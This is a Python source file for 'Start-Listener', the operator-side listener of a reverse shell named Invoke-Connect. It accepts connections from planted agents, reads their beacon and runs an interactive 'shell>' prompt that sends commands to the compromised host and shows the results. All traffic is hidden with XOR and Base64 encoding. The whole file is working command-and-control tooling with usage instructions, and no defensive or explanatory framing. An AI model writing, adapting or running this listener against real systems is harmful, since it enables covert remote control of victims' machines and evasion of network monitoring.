#!/usr/bin/env python3
"""
Listener for Invoke-Connect reverse shell.
Handles XOR+Base64 encrypted command/response channel.

Usage:
    python3 Start-Listener.py -p 4444
    python3 Start-Listener.py -p 4444 -k 0xAA
"""

import socket
import base64
import argparse
import sys
import readline  # arrow keys + history


def xor_encode(data: bytes, key: int) -> str:
    encoded = bytes(b ^ key for b in data)
    return base64.b64encode(encoded).decode()


def xor_decode(b64: str, key: int) -> str:
    raw = base64.b64decode(b64)
    decoded = bytes(b ^ key for b in raw)
    return decoded.decode("utf-8", errors="replace")


def handle_client(conn: socket.socket, addr: tuple, key: int):
    print(f"\n[+] Connection from {addr[0]}:{addr[1]}")

    f = conn.makefile("r", encoding="utf-8", errors="replace")

    # Read initial beacon
    try:
        beacon = f.readline().strip()
        if beacon:
            info = xor_decode(beacon, key)
            print(f"[+] Agent: {info}")
    except Exception:
        pass

    print("[*] Type 'exit' to kill the agent, Ctrl+C to detach\n")

    try:
        while True:
            cmd = input(f"shell> ")
            if not cmd.strip():
                continue

            # XOR encode and send
            encrypted = xor_encode(cmd.encode(), key)
            conn.sendall((encrypted + "\n").encode())

            if cmd.strip() == "exit":
                print("[*] Exit sent")
                break

            # Read response lines until EOF marker
            output_lines = []
            while True:
                line = f.readline().strip()
                if not line:
                    break
                decoded = xor_decode(line, key)
                if decoded == "<<EOF>>":
                    break
                output_lines.append(decoded)

            print("\n".join(output_lines))

    except KeyboardInterrupt:
        print("\n[*] Detached (agent still running)")
    except (BrokenPipeError, ConnectionResetError):
        print("\n[-] Connection lost")
    finally:
        conn.close()


def main():
    parser = argparse.ArgumentParser(description="Listener for Invoke-Connect")
    parser.add_argument("-p", "--port", type=int, required=True, help="Listen port")
    parser.add_argument("-k", "--key", type=lambda x: int(x, 0), default=0xAA,
                        help="XOR key (default: 0xAA)")
    parser.add_argument("-b", "--bind", default="0.0.0.0", help="Bind address")
    args = parser.parse_args()

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind((args.bind, args.port))
    srv.listen(1)

    print(f"[*] Listening on {args.bind}:{args.port} (XOR key: 0x{args.key:02X})")
    print("[*] Waiting for agent...\n")

    try:
        while True:
            conn, addr = srv.accept()
            handle_client(conn, addr, args.key)
            print("\n[*] Waiting for next agent...\n")
    except KeyboardInterrupt:
        print("\n[*] Listener stopped")
    finally:
        srv.close()


if __name__ == "__main__":
    main()
